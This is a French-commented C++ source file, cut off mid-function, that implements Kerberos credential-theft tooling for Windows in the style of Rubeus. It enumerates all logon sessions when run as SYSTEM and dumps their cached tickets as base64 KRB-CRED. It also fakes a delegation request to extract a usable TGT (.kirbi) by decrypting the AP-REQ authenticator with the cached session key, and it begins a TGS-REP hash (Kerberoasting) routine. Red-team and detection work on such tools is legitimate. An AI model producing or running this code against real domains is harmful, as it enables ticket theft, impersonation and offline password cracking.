#include "ticket.h"


#include <string>
#include <iostream>
#include <sstream>
#include <iomanip>
#include <cstddef>
#include <vector>
#include <algorithm>
#include <list>

#include <sddl.h>
#include <sspi.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <dsgetdc.h>
#include <lm.h>

#include "asn1.h"
#include "../lib/base64.h"
#include "../lib/encoding.h"

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "Secur32.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "Netapi32.lib")

#define KRB_KEY_USAGE_TGS_REP_EP_SESSION_KEY   8
#define KRB_KEY_USAGE_AP_REQ_AUTHENTICATOR     11
#define KRB_KEY_USAGE_KRB_CRED_ENCRYPTED_PART  14
#define GSS_CHECKSUM_TYPE                      0x8003
#define GSS_C_DELEG_FLAG                       0x01


static std::wstring unicode_to_wstring(
    const UNICODE_STRING& str)
{
    if (!str.Buffer || !str.Length)
        return L"";

    return std::wstring(
        str.Buffer,
        str.Length / sizeof(wchar_t)
    );
}

static std::wstring kerberos_time_to_string(
    const LARGE_INTEGER& time)
{
    if (time.QuadPart <= 0)
        return L"N/A";

    FILETIME ft{};
    ft.dwLowDateTime = time.LowPart;
    ft.dwHighDateTime = static_cast<DWORD>(time.HighPart);

    SYSTEMTIME st{};

    if (!FileTimeToSystemTime(&ft, &st))
        return L"Invalid time";

    wchar_t buffer[64]{};

    swprintf_s(
        buffer, 64,
        L"%04u-%02u-%02u %02u:%02u:%02u UTC",
        st.wYear, st.wMonth, st.wDay,
        st.wHour, st.wMinute, st.wSecond
    );

    return buffer;
}

static std::wstring kerberos_encryption_type(LONG type)
{
    switch (type)
    {
    case 1:  return L"DES-CBC-CRC";
    case 3:  return L"DES-CBC-MD5";
    case 16: return L"DES3-CBC-SHA1";
    case 17: return L"AES128-CTS-HMAC-SHA1-96";
    case 18: return L"AES256-CTS-HMAC-SHA1-96";
    case 19: return L"AES128-CTS-HMAC-SHA256-128";
    case 20: return L"AES256-CTS-HMAC-SHA384-192";
    case 23: return L"RC4-HMAC";
    default: return L"Unknown (" + std::to_wstring(type) + L")";
    }
}


std::wstring TicketFlagsToString(uint32_t flags) {
    struct FlagEntry { uint32_t value; const wchar_t* name; };

    static const FlagEntry kFlags[] = {
        { 0x80000000, L"reserved" },
        { 0x40000000, L"forwardable" },
        { 0x20000000, L"forwarded" },
        { 0x10000000, L"proxiable" },
        { 0x08000000, L"proxy" },
        { 0x04000000, L"may_postdate" },
        { 0x02000000, L"postdated" },
        { 0x01000000, L"invalid" },
        { 0x00800000, L"renewable" },
        { 0x00400000, L"initial" },
        { 0x00200000, L"pre_authent" },
        { 0x00100000, L"hw_authent" },
        { 0x00040000, L"ok_as_delegate" },  // = cname_in_pa_data
        { 0x00020000, L"anonymous" },
        { 0x00010000, L"name_canonicalize" }, // = enc_pa_rep
        { 0x00000001, L"reserved1" },
    };

    std::wstring result;

    for (const auto& f : kFlags) {
        if (flags & f.value) {
            if (!result.empty()) {
                result += L' ';
            }
            result += f.name;
        }
    }

    if (result.empty()) {
        result = L"empty";
    }

    return result;
}

std::list<LUID> EnumerateLogonSessions() {
    std::list<LUID> luids;
    ULONG sessionCount = 0;
    PLUID sessionList = nullptr;

    NTSTATUS status = LsaEnumerateLogonSessions(&sessionCount, &sessionList);

    if (status != STATUS_SUCCESS) {
        DWORD error = LsaNtStatusToWinError(status);
        //std::cerr << "LsaEnumerateLogonSessions failed: 0x" << std::hex << error << std::endl;
        return luids; // Liste vide
    }

    // Copier les LUIDs dans la liste
    for (ULONG i = 0; i < sessionCount; i++) {
        luids.push_back(sessionList[i]);
    }

    // Libérer la mémoire allouée par LSA
    LsaFreeReturnBuffer(sessionList);

    return luids;
}

// Vérifie le token du thread s'il existe, sinon le token du processus
bool IsSystem() {
    HANDLE hToken = nullptr;
    HANDLE hOwnedToken = nullptr;
    bool result = false;

    // 1. D'abord, essayer le token du thread (impersonation)
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, FALSE, &hToken)) {
        // Pas de token de thread -> fallback sur le token du processus
        if (GetLastError() == ERROR_NO_TOKEN) {
            if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
                return false;
            }
            hOwnedToken = hToken;
        }
        else {
            return false;
        }
    }
    else {
        hOwnedToken = hToken;
    }

    // 2. Vérifier l'appartenance au SID SYSTEM
    PSID systemSid = nullptr;
    if (ConvertStringSidToSidW(L"S-1-5-18", &systemSid)) {
        BOOL isMember = FALSE;
        if (CheckTokenMembership(nullptr, systemSid, &isMember)) {
            result = (isMember != FALSE);
        }
        LocalFree(systemSid);
    }

    CloseHandle(hOwnedToken);
    return result;
}


std::wstring get_kerberos_triage(bool dump)
{
    std::wstringstream output;

    HANDLE lsa = nullptr;
    ULONG packageId = 0;

    output << L"=== Kerberos Ticket Cache ===\n\n";

    // Connect to LSA
    NTSTATUS status = LsaConnectUntrusted(&lsa);

    if (status != 0)
    {
        output << L"[!] LsaConnectUntrusted failed: 0x"
            << std::hex << static_cast<ULONG>(status)
            << L"\n";

        return output.str();
    }

    // Locate Kerberos authentication package
    char packageName[] = "Kerberos";

    LSA_STRING package{};
    package.Buffer = packageName;
    package.Length = sizeof(packageName) - 1;
    package.MaximumLength = sizeof(packageName);

    status = LsaLookupAuthenticationPackage(
        lsa,
        &package,
        &packageId
    );

    if (status != 0)
    {
        output << L"[!] LsaLookupAuthenticationPackage failed: 0x"
            << std::hex << static_cast<ULONG>(status)
            << L"\n";

        LsaDeregisterLogonProcess(lsa);

        return output.str();
    }

    std::list<LUID> luid_list;
    if (IsSystem())
    {
        luid_list = EnumerateLogonSessions();
    }
    else
    {
        luid_list.push_back(LUID{});
    }

    for (const LUID& luid : luid_list) {

        // Query metadata for the current logon session
        KERB_QUERY_TKT_CACHE_REQUEST request{};

        request.MessageType = KerbQueryTicketCacheExMessage;
        request.LogonId = luid;

        PVOID response = nullptr;
        ULONG responseSize = 0;
        NTSTATUS protocolStatus = 0;

        status = LsaCallAuthenticationPackage(
            lsa,
            packageId,
            &request,
            sizeof(request),
            &response,
            &responseSize,
            &protocolStatus
        );

        if (status != 0 || protocolStatus != 0)
        {
            output << L"[!] Kerberos cache query failed\n"
                << L"    NTSTATUS: 0x"
                << std::hex << static_cast<ULONG>(status)
                << L"\n"
                << L"    ProtocolStatus: 0x"
                << static_cast<ULONG>(protocolStatus)
                << std::dec << L"\n";
        }
        else if (
            response &&
            responseSize >= offsetof(
                KERB_QUERY_TKT_CACHE_EX_RESPONSE,
                Tickets))
        {
            auto* cache =
                static_cast<KERB_QUERY_TKT_CACHE_EX_RESPONSE*>(
                    response
                    );

            const size_t maxTickets =
                (responseSize - offsetof(
                    KERB_QUERY_TKT_CACHE_EX_RESPONSE,
                    Tickets
                )) / sizeof(KERB_TICKET_CACHE_INFO_EX);

            if (cache->CountOfTickets > maxTickets)
            {
                output << L"[!] Invalid response size\n";
            }
            else
            {
                output << L"Cached tickets: "
                    << cache->CountOfTickets
                    << L"\n\n";

                for (ULONG i = 0; i < cache->CountOfTickets; ++i)
                {
                    const auto& ticket = cache->Tickets[i];

                    output
                        << L"Ticket #" << i << L"\n"

                        << L"  Client     : "
                        << unicode_to_wstring(ticket.ClientName)
                        << L"@"
                        << unicode_to_wstring(ticket.ClientRealm)
                        << L"\n"

                        << L"  Server     : "
                        << unicode_to_wstring(ticket.ServerName)
                        << L"@"
                        << unicode_to_wstring(ticket.ServerRealm)
                        << L"\n"

                        << L"  Encryption : "
                        << kerberos_encryption_type(
                            ticket.EncryptionType)
                        << L"\n"

                        << L"  Flags      : "
                        << TicketFlagsToString(ticket.TicketFlags)
                        << L"\n"

                        << L"  Start      : "
                        << kerberos_time_to_string(
                            ticket.StartTime)
                        << L"\n"

                        << L"  End        : "
                        << kerberos_time_to_string(
                            ticket.EndTime)
                        << L"\n"

                        << L"  Renew      : "
                        << kerberos_time_to_string(
                            ticket.RenewTime)
                        << L"\n\n";

                    if (dump)
                    {
                        std::vector<BYTE> krbCred = RequestServiceTicket(lsa, packageId, request.LogonId, unicode_to_wstring(ticket.ServerName), output, ticket.TicketFlags);
                    }
                }
            }
        }
        else
        {
            output << L"[!] Invalid LSA response\n";
        }

        if (response)
            LsaFreeReturnBuffer(response);

    }

    LsaDeregisterLogonProcess(lsa);


    return output.str();
}


std::vector<BYTE> RequestServiceTicket(
    HANDLE lsaHandle,
    ULONG authPackage,
    LUID userLogonID,
    const std::wstring& targetName,
    std::wstringstream& output,
    ULONG ticketFlags)
{
    std::vector<BYTE> encodedTicket;
    PVOID responsePointer = nullptr;
    ULONG returnBufferLength = 0;
    NTSTATUS protocolStatus = 0;

    // Construction de la requête
    KERB_RETRIEVE_TKT_REQUEST request{};
    request.MessageType = KerbRetrieveEncodedTicketMessage;
    request.LogonId = userLogonID;
    // NOTE : spécifier des flags autres que 0x0 peut provoquer une non-correspondance
    // dans le cache et forcer la demande d'un nouveau ticket non mis en cache.

    request.TicketFlags = 0x0;
    request.CacheOptions = KERB_RETRIEVE_TICKET_AS_KERB_CRED;
    request.EncryptionType = 0x0;

    // Le buffer doit être : struct KERB_RETRIEVE_TKT_REQUEST + chaîne UNICODE du SPN
    USHORT targetNameBytes = (USHORT)(targetName.size() * sizeof(wchar_t));
    SIZE_T structSize = sizeof(KERB_RETRIEVE_TKT_REQUEST);
    SIZE_T bufferSize = structSize + targetNameBytes;

    // Initialisation de la UNICODE_STRING TargetName
    request.TargetName.Length = targetNameBytes;
    request.TargetName.MaximumLength = targetNameBytes;
    request.TargetName.Buffer = nullptr; // pointeur corrigé après copie

    BYTE* unmanagedBuffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufferSize);
    if (!unmanagedBuffer)
        return encodedTicket;

    memcpy(unmanagedBuffer, &request, structSize);
    memcpy(unmanagedBuffer + structSize, targetName.c_str(), targetNameBytes);

    // Fix-up propre, sans offsetof manuel
    auto* pReq = (PKERB_RETRIEVE_TKT_REQUEST)unmanagedBuffer;
    pReq->TargetName.Buffer = (PWSTR)(unmanagedBuffer + structSize);

    // Mise à jour du pointeur Buffer de TargetName (offset dans la struct)
    // L'offset de TargetName.Buffer = offset de TargetName + taille de USHORT*2
    SIZE_T targetNameOffset = offsetof(KERB_RETRIEVE_TKT_REQUEST, TargetName);
    SIZE_T bufferFieldOffset = offsetof(KERB_RETRIEVE_TKT_REQUEST, TargetName)
        + offsetof(UNICODE_STRING, Buffer);   // = 8 en x64, 4 en x86
    *(PVOID*)(unmanagedBuffer + bufferFieldOffset) = unmanagedBuffer + structSize;

    // Appel effectif
    NTSTATUS retCode = LsaCallAuthenticationPackage(
        lsaHandle,
        authPackage,
        unmanagedBuffer,
        (ULONG)bufferSize,
        &responsePointer,
        &returnBufferLength,
        &protocolStatus);

    ULONG winError = LsaNtStatusToWinError(protocolStatus);

    if (retCode == STATUS_SUCCESS && winError == 0 && returnBufferLength != 0)
    {
        auto* response = (PKERB_RETRIEVE_TKT_RESPONSE)responsePointer;
        ULONG encodedTicketSize = response->Ticket.EncodedTicketSize;

        encodedTicket.resize(encodedTicketSize);
        memcpy(encodedTicket.data(), response->Ticket.EncodedTicket, encodedTicketSize);

        output << L"Ticket DUMPED !!!!!\n";

        std::string str_data(reinterpret_cast<const char*>(encodedTicket.data()), encodedTicket.size());

        std::string base64_data = base64_encode(str_data);
        output << stringToWstring(base64_data);

        output << L"\n\n";

    }
    else
    {
        LPWSTR errorMsg = nullptr;
        FormatMessageW(
            FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
            nullptr, winError, MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
            (LPWSTR)&errorMsg, 0, nullptr);

        output << L"\r\n[X] Error " << winError
            << L" calling LsaCallAuthenticationPackage() for target \""
            << targetName << L"\" : "
            << (errorMsg ? errorMsg : L"(unknown)") << L"\n\n";

        if (errorMsg) LocalFree(errorMsg);
    }

    // Nettoyage
    if (responsePointer)
        LsaFreeReturnBuffer(responsePointer);
    HeapFree(GetProcessHeap(), 0, unmanagedBuffer);

    return encodedTicket;
}






//=====================================================================
// Helpers
//=====================================================================

static std::string Base64Encode(const uint8_t* data, size_t len)
{
    DWORD strLen = 0;
    CryptBinaryToStringA(data, (DWORD)len, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, NULL, &strLen);
    std::string out(strLen, '\0');
    CryptBinaryToStringA(data, (DWORD)len, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, &out[0], &strLen);
    out.resize(strLen);
    return out;
}

static long SearchPattern(const uint8_t* pattern, size_t patternLen, const uint8_t* buf, size_t bufLen)
{
    if (bufLen < patternLen) return -1;
    for (size_t i = 0; i <= bufLen - patternLen; i++)
        if (memcmp(buf + i, pattern, patternLen) == 0) return (long)i;
    return -1;
}



//=====================================================================
// Crypto 
//=====================================================================


#pragma pack(push, 1)
typedef struct _KERB_ECRYPT {
    long  Type0;        // 0
    long  BlockSize;    // 4
    long  Type1;        // 8
    long  KeySize;      // 12
    long  Size;         // 16
    long  Type2;        // 20
    long  Type3;        // 24
#ifdef _WIN64
    long  Pad28;        // 28  <- alignement pointeur 8 octets (pack(1) ne padde pas !)
#endif
    void* AlgName;      // 32 (x64) / 28 (x86)
    void* Initialize;   // 40 / 32
    void* Encrypt;      // 48 / 36
    void* Decrypt;      // 56 / 40
    void* Finish;       // 64 / 44
    void* HashPassword; // 72 / 48
    void* RandomKey;    // 80 / 52
    void* Control;      // 88 / 56
    void* Unk0;         // 96 / 60
    void* Unk1;         // 104 / 64
    void* Unk2;         // 112 / 68
} KERB_ECRYPT, * PKERB_ECRYPT;
#pragma pack(pop)

#ifdef _WIN64
static_assert(offsetof(KERB_ECRYPT, AlgName) == 32, "AlgName offset faux");
static_assert(offsetof(KERB_ECRYPT, Initialize) == 40, "Initialize offset faux");
static_assert(offsetof(KERB_ECRYPT, Decrypt) == 56, "Decrypt offset faux");
static_assert(offsetof(KERB_ECRYPT, Finish) == 64, "Finish offset faux");
static_assert(sizeof(KERB_ECRYPT) == 120, "taille x64 fausse");
#else
static_assert(offsetof(KERB_ECRYPT, Initialize) == 32, "Initialize offset faux");
static_assert(offsetof(KERB_ECRYPT, Decrypt) == 40, "Decrypt offset faux");
static_assert(sizeof(KERB_ECRYPT) == 72, "taille x86 fausse");
#endif



typedef int  (WINAPI* PCDLOCATECSYSTEM)(long, PKERB_ECRYPT*);
typedef long (WINAPI* PKERB_ECRYPT_INITIALIZE)(const void*, unsigned long, unsigned long, void**);
typedef long (WINAPI* PKERB_ECRYPT_DECRYPT)(void*, const void*, unsigned long, void*, unsigned long*);
typedef void (WINAPI* PKERB_ECRYPT_FINISH)(void**);

std::vector<uint8_t> KerberosDecrypt(long etype, int keyUsage,
    const std::vector<uint8_t>& sessionKey,
    const std::vector<uint8_t>& data)
{
    printf("[*] KerberosDecrypt: etype=%ld keyUsage=%d keyLen=%zu dataLen=%zu\n",
        etype, keyUsage, sessionKey.size(), data.size());

    std::vector<uint8_t> empty;
    if (sessionKey.empty() || data.empty()) { printf("[X] key ou data vide\n"); return empty; }

    HMODULE hCrypt = LoadLibraryW(L"cryptdll.dll");
    if (!hCrypt) { printf("[X] LoadLibrary cryptdll: gle=%lu\n", GetLastError()); return empty; }

    PCDLOCATECSYSTEM pLocate = (PCDLOCATECSYSTEM)GetProcAddress(hCrypt, "CDLocateCSystem");
    if (!pLocate) { printf("[X] CDLocateCSystem introuvable\n"); FreeLibrary(hCrypt); return empty; }

    PKERB_ECRYPT cs = NULL;
    int st = pLocate(etype, &cs);
    if (st != 0 || !cs) {
        printf("[X] CDLocateCSystem(%ld) -> 0x%08X\n", etype, st);
        FreeLibrary(hCrypt);
        return empty;
    }

    if (!cs->Initialize || !cs->Decrypt || !cs->Finish) {
        printf("[X] vtable incomplete\n");
        FreeLibrary(hCrypt);
        return empty;
    }

    void* ctx = NULL;
    printf("[*] Initialize...\n");

    long status = ((PKERB_ECRYPT_INITIALIZE)cs->Initialize)(
        sessionKey.data(), (unsigned long)sessionKey.size(),
        (unsigned long)keyUsage, &ctx);
    printf("[*] Initialize -> 0x%08lX ctx=%p\n", status, ctx);
    if (status != 0 || !ctx) { FreeLibrary(hCrypt); return empty; }

    unsigned long outCap = (unsigned long)data.size();
    if (data.size() % cs->BlockSize != 0)
        outCap += cs->BlockSize - (unsigned long)(data.size() % cs->BlockSize);
    outCap += cs->Size;

    std::vector<uint8_t> out(outCap);
    unsigned long outLen = outCap;   // in/out : Decrypt lit la capacité ici

    printf("[*] Decrypt(%zu bytes, outCap=%lu)...\n", data.size(), outCap);
    status = ((PKERB_ECRYPT_DECRYPT)cs->Decrypt)(
        ctx, data.data(), (unsigned long)data.size(), out.data(), &outLen);
    printf("[*] Decrypt -> 0x%08lX outLen=%lu\n", status, outLen);

    printf("[*] Finish...\n");
    ((PKERB_ECRYPT_FINISH)cs->Finish)(&ctx);
    printf("[+] Finish OK\n");

    FreeLibrary(hCrypt);

    if (status != 0) {
        printf("[X] Decrypt status=0x%08lX\n", status);
        return empty;
    }

    out.resize(outLen);
    printf("[+] plain: ");
    for (unsigned long i = 0; i < outLen; i++) printf("%02X", out[i]);
    printf("\n");
    return out;
}

//=====================================================================
// GetEncryptionKeyFromCache
//=====================================================================

std::vector<uint8_t> GetEncryptionKeyFromCache(const std::wstring& target, long etype)
{
    std::vector<uint8_t> sessionKey;

    char name[] = "kerberos";
    LSA_STRING lsaString;
    lsaString.Length = (USHORT)strlen(name);
    lsaString.MaximumLength = lsaString.Length + 1;
    lsaString.Buffer = name;

    HANDLE lsaHandle = NULL;
    NTSTATUS status = LsaConnectUntrusted(&lsaHandle);
    if (status != 0) {
        printf("[X] LsaConnectUntrusted: 0x%lx\n", LsaNtStatusToWinError(status));
        return sessionKey;
    }

    ULONG authPackage = 0;
    status = LsaLookupAuthenticationPackage(lsaHandle, &lsaString, &authPackage);
    if (status != 0) {
        printf("[X] LsaLookupAuthenticationPackage: 0x%lx\n", LsaNtStatusToWinError(status));
        LsaDeregisterLogonProcess(lsaHandle);
        return sessionKey;
    }

    KERB_RETRIEVE_TKT_REQUEST request = {};
    request.MessageType = KerbRetrieveEncodedTicketMessage;
    request.CacheOptions = KERB_RETRIEVE_TICKET_USE_CACHE_ONLY;
    request.EncryptionType = (ULONG)etype;
    request.TargetName.Length = (USHORT)(target.size() * sizeof(wchar_t));
    request.TargetName.MaximumLength = request.TargetName.Length + sizeof(wchar_t);

    SIZE_T structSize = sizeof(KERB_RETRIEVE_TKT_REQUEST);
    SIZE_T totalSize = structSize + request.TargetName.MaximumLength;
    uint8_t* buffer = (uint8_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, totalSize);
    if (!buffer) { LsaDeregisterLogonProcess(lsaHandle); return sessionKey; }

    memcpy(buffer, &request, structSize);
    memcpy(buffer + structSize, target.c_str(), request.TargetName.Length);
    // TargetName.Buffer pointe juste apres la structure (offset portable, pas en dur)
    *(PWSTR*)(buffer + offsetof(KERB_RETRIEVE_TKT_REQUEST, TargetName.Buffer)) =
        (PWSTR)(buffer + structSize);

    PVOID response = NULL;
    ULONG responseLength = 0;
    NTSTATUS protocolStatus = 0;
    status = LsaCallAuthenticationPackage(lsaHandle, authPackage, buffer, (ULONG)totalSize,
        &response, &responseLength, &protocolStatus);
    DWORD winError = LsaNtStatusToWinError((ULONG)protocolStatus);

    if (status == 0 && winError == 0 && responseLength != 0) {
        auto* resp = (KERB_RETRIEVE_TKT_RESPONSE*)response;
        sessionKey.assign(resp->Ticket.SessionKey.Value,
            resp->Ticket.SessionKey.Value + resp->Ticket.SessionKey.Length);
    }
    else {
        printf("[X] Erreur %lu LsaCallAuthenticationPackage() pour \"%ls\"\n", winError, target.c_str());
    }

    if (response) LsaFreeReturnBuffer(response);
    HeapFree(GetProcessHeap(), 0, buffer);
    LsaDeregisterLogonProcess(lsaHandle);
    return sessionKey;
}




//=====================================================================
// RequestFakeDelegTicket
//=====================================================================

std::wstring RequestFakeDelegTicket(const std::wstring& targetSPN)
{
    std::wstringstream output;

    if (targetSPN.empty()) {
        output << L"[X] Fournis un SPN cible (ex: cifs/dc.domain.com)\n";
        return output.str();
    }

    CredHandle hCred = {};
    TimeStamp ptsExpiry = {};
    SECURITY_STATUS status = AcquireCredentialsHandleW(NULL, (SEC_WCHAR*)L"Kerberos",
        SECPKG_CRED_OUTBOUND, NULL, NULL, NULL, NULL,
        &hCred, &ptsExpiry);
    if (status != SEC_E_OK) {
        output << L"[X] AcquireCredentialsHandle: 0x";
        output << std::hex << static_cast<ULONG>(status);
        output << L"\n";
        return output.str();
    }

    CtxtHandle clientContext = {};
    ULONG contextAttributes = 0;
    TimeStamp clientLifeTime = {};

    std::vector<uint8_t> tokenBuf(12288, 0);
    SecBuffer outBuffer;
    outBuffer.cbBuffer = (ULONG)tokenBuf.size();
    outBuffer.BufferType = SECBUFFER_TOKEN;
    outBuffer.pvBuffer = tokenBuf.data();
    SecBufferDesc outDesc = { SECBUFFER_VERSION, 1, &outBuffer };

    output << "[*] InitializeSecurityContext (fake delegation) vers '";
    output << targetSPN.c_str();
    output << "'\n";

    SECURITY_STATUS status2 = InitializeSecurityContextW(&hCred, NULL, (SEC_WCHAR*)targetSPN.c_str(),
        ISC_REQ_DELEGATE | ISC_REQ_MUTUAL_AUTH,  // ISC_REQ_ALLOCATE_MEMORY removed
        0, SECURITY_NATIVE_DREP, NULL, 0,
        &clientContext, &outDesc, &contextAttributes, &clientLifeTime);

    if (status2 != SEC_E_OK && status2 != SEC_I_CONTINUE_NEEDED) {
        output << "[X] InitializeSecurityContext: 0x";
        output << std::hex << static_cast<ULONG>(status2);
        output << L"\n";
        FreeCredentialsHandle(&hCred);
        return output.str();
    }
    output << L"[+] Kerberos GSS-API initialization success!\n";

    if (!(contextAttributes & ISC_REQ_DELEGATE)) {
        output << L"[X] Le client n'a pas le droit de deleguer vers : ";
        output << targetSPN.c_str();
        output << L"\n";
        DeleteSecurityContext(&clientContext);
        FreeCredentialsHandle(&hCred);
        return output.str();
    }
    output << L"[+] Delegation OK, l'AP-REQ est dans la sortie GSS-API.\n";

    // OID Kerberos : 1.2.840.113554.1.2.2
    static const uint8_t KerberosV5[] =
    { 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x12, 0x01, 0x02, 0x02 };

    long index = SearchPattern(KerberosV5, sizeof(KerberosV5), tokenBuf.data(), outBuffer.cbBuffer);
    if (index <= 0) {
        output << L"[X] OID Kerberos introuvable dans le buffer de sortie\n";
        goto cleanup;
    }

    {
        size_t startIndex = (size_t)index + sizeof(KerberosV5);
        if (startIndex + 2 > outBuffer.cbBuffer ||
            tokenBuf[startIndex] != 0x01 || tokenBuf[startIndex + 1] != 0x00) { // TOK_ID_KRB_AP_REQ
            output << L"[X] TOK_ID_KRB_AP_REQ introuvable\n";
            goto cleanup;
        }
        startIndex += 2;

        Asn1 apReq;
        if (!DerDecode(tokenBuf.data() + startIndex, outBuffer.cbBuffer - startIndex, apReq)
            || apReq.sub.empty()) {
            output << L"[X] Erreur de decodage AP-REQ\n";
            goto cleanup;
        }

        // itere sur les champs de la SEQUENCE AP-REQ, cherche [4] authenticator
        const Asn1* authField = FindCtx(apReq.sub[0], 4);

        if (!authField || authField->sub.empty()) {
            output << L"[X] Champ [4] (authenticator) introuvable dans l'AP-REQ\n";
            goto cleanup;
        }

        // EncryptedData ::= SEQUENCE { [0] etype, [1] kvno, [2] cipher }
        const Asn1& encData = authField->sub[0];
        const Asn1* etypeField = FindCtx(encData, 0);
        const Asn1* cipherField = FindCtx(encData, 2);
        if (!etypeField || !cipherField || etypeField->sub.empty() || cipherField->sub.empty()) {
            output << L"[X] EncryptedData malforme\n";
            goto cleanup;
        }

        long authenticatorEtype = Asn1Integer(etypeField->sub[0]);
        const Asn1& cipherOctets = cipherField->sub[0];
        std::vector<uint8_t> cipherBytes(cipherOctets.data);

        output << L"[*] Authenticator etype: ";
        output << authenticatorEtype;
        output << L"\n";

        // session key du service ticket, depuis le cache LSA
        std::vector<uint8_t> key = GetEncryptionKeyFromCache(targetSPN, authenticatorEtype);
        if (key.empty()) {
            output << L"[X] Impossible d'extraire la session key du cache pour ";
            output << targetSPN.c_str();
            output << L"\n";
            goto cleanup;
        }

        output << "[*] Session key du service ticket : ";
        output << stringToWstring(Base64Encode(key.data(), key.size()));
        output << L"\n";

        // decrypte l'authenticator (usage 11)
        auto rawAuth = KerberosDecrypt(authenticatorEtype,
            KRB_KEY_USAGE_AP_REQ_AUTHENTICATOR, key, cipherBytes);
        if (rawAuth.empty()) {
            output << L"[X] Echec du dechiffrement de l'authenticator\n";
            goto cleanup;
        }

        // NE PAS sauter de confounder : cryptdll.dll le strippe déjà.
        output << L"[*] Premier byte: 0x";
        wchar_t buf[8];
        swprintf_s(buf, L"%02X", rawAuth[0]);
        output << buf << L"\n";   // doit afficher 0x62


        {
            Asn1 auth;
            if (!DerDecode(rawAuth.data(), rawAuth.size(), auth) || auth.sub.empty()) {
                output << "[X] Erreur de decodage de l'authenticator\n";
                goto cleanup;
            }
            
            output << L"[+] Authenticator dechiffre et decode avec succes\n";

            // cherche [3] cksum
            const Asn1* cksumField = FindCtx(auth.sub[0], 3);
            if (!cksumField) {
                output << "[X] Pas de checksum dans l'authenticator\n";
                goto cleanup;
            }

            const Asn1* cksumTypeField = FindCtx(cksumField->sub[0], 0);
            const Asn1* cksumValueField = FindCtx(cksumField->sub[0], 1);
            if (!cksumTypeField || !cksumValueField ||
                cksumTypeField->sub.empty() || cksumValueField->sub.empty()) {
                output << "[X] Checksum malforme\n";
                goto cleanup;
            }

            long cksumtype = Asn1Integer(cksumTypeField->sub[0]);
            if (cksumtype != GSS_CHECKSUM_TYPE) {
                output << "[X] Checksum invalide : ";
                output << cksumtype;
                output << L"\n";
                goto cleanup;
            }

            const Asn1& co = cksumValueField->sub[0];
            std::vector<uint8_t> checksumBytes(co.data);
            if (checksumBytes.size() < 28) {
                output << "[X] Checksum trop court (";
                output << checksumBytes.size();
                output << L" octets)\n";
                goto cleanup;
            }

            // champs du GSS checksum :
            //   [16..19] Flags (LE)   [24..25] DlgOpt   [26..27] DLen (LE)   [28..] Deleg
            uint32_t gssFlags = *(uint32_t*)&checksumBytes[20];  // flags à offset 20, pas 16

            output << L"[*] GSS flags: 0x";
            wchar_t fbuf[16];
            swprintf_s(fbuf, L"%08X", gssFlags);
            output << fbuf;
            output << L" (checksum size=";
            output << checksumBytes.size();
            output << L")\n";

            // dump des 32 premiers bytes du checksum
            output << L"[*] Checksum[0..31]: ";
            for (size_t i = 0; i < checksumBytes.size() && i < 32; i++) {
                swprintf_s(fbuf, L"%02X ", checksumBytes[i]);
                output << fbuf;
            }
            output << L"\n";


            if (!(gssFlags & GSS_C_DELEG_FLAG)) {
                output << "[X] GSS_C_DELEG_FLAG absent du checksum\n";
                goto cleanup;
            }

            uint16_t dLen = *(uint16_t*)&checksumBytes[26];
            if (checksumBytes.size() < 28u + dLen) {
                output << "[X] DLen (";
                output << dLen;
                output << L") depasse la taille du checksum\n";
                goto cleanup;
            }

            // les bytes KRB-CRED extraits SONT le .kirbi final
            std::vector<uint8_t> finalTGTBytes;
            finalTGTBytes.assign(checksumBytes.begin() + 28,
                checksumBytes.begin() + 28 + dLen);

            std::string kirbi = Base64Encode(finalTGTBytes.data(), finalTGTBytes.size());

            output << L"[*] base64(ticket.kirbi):\n";

            output << stringToWstring(kirbi);

            
        }
    }

cleanup:
    DeleteSecurityContext(&clientContext);
    FreeCredentialsHandle(&hCred);
    return output.str();
}


// ---------------------------------------------------------------
// Utilitaires
// ---------------------------------------------------------------

static std::vector<std::wstring> Split(const std::wstring& s, size_t chunkSize)
{
    std::vector<std::wstring> parts;
    for (size_t i = 0; i < s.size(); i += chunkSize)
        parts.push_back(s.substr(i, chunkSize));
    return parts;
}

std::wstring GetTGSRepHash(const std::wstring& spn,
    const std::wstring& userName,
    std::wstring domain,
    const std::wstring& password   // vide = contexte courant
    )
{
    std::wstringstream output;

    CredHandle credHandle = {};
    TimeStamp expiry = {};
    SECURITY_STATUS status;
    SEC_WINNT_AUTH_IDENTITY_W authId = {};
    bool useCreds = !password.empty();

    if (useCreds)
    {
        authId.User = (unsigned short*)userName.c_str();
        authId.UserLength = (ULONG)userName.size();
        authId.Domain = (unsigned short*)domain.c_str();
        authId.DomainLength = (ULONG)domain.size();
        authId.Password = (unsigned short*)password.c_str();
        authId.PasswordLength = (ULONG)password.size();
        authId.Flags = SEC_WINNT_AUTH_IDENTITY_UNICODE;
    }

    // AcquireCredentialsHandle avec le package Kerberos
    status = AcquireCredentialsHandleW(
        NULL,
        (SEC_WCHAR*)MICROSOFT_KERBEROS_NAME_W,
        SECPKG_CRED_OUTBOUND,
        NULL,
        useCreds ? &authId : NULL,
        NULL, NULL,
        &credHandle,
        &expiry);

    if (status != SEC_E_OK)
    {
        output << L"[!] AcquireCredentialsHandle a échoué : 0x" << std::hex << status << std::endl;
        return output.str();
    }

    // Préparer le buffer de sortie pour le token AP-REQ
    CtxtHandle ctxHandle = {};
    ULONG contextAttr = 0;
    SecBuffer outBuffer = {};
    SecBufferDesc outBufferDesc = {};

    PSecPkgInfoW pkgInfo = nullptr;
    status = QuerySecurityPackageInfoW((SEC_WCHAR*)MICROSOFT_KERBEROS_NAME_W, &pkgInfo);
    if (status != SEC_E_OK)
    {
